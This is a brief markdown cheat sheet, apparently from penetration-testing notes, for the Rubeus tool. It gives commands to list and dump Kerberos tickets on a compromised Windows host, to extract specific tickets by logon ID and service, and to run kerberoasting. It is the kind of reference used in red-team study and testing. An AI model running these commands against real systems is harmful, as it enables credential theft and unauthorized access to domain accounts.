# Rubeus

https://github.com/GhostPack/Rubeus

## List kerberos tickets
* This will list the Kerberos tickets in the current session. 
    * If it is run from an admin shell, it will get kerberos tickets for every session on the compromised host. 

```
Rubeus.exe triage
```

## Extract kerberos tickets

* Use the dump command. If low privileged it will only dump tickets for current user, if high privileged it will dump tickets for every session.

```
Rubeus.exe dump
```

* To dump a specific ticket, use the `/luid` and '/service` parameters.

```
Rubeus.exe dump /luid:<luid> /service:<service>
```

* The `/nowrap` option will format the base64 onto a single line.

## Kerberoast

```
Rubeus.exe kerberoast
```




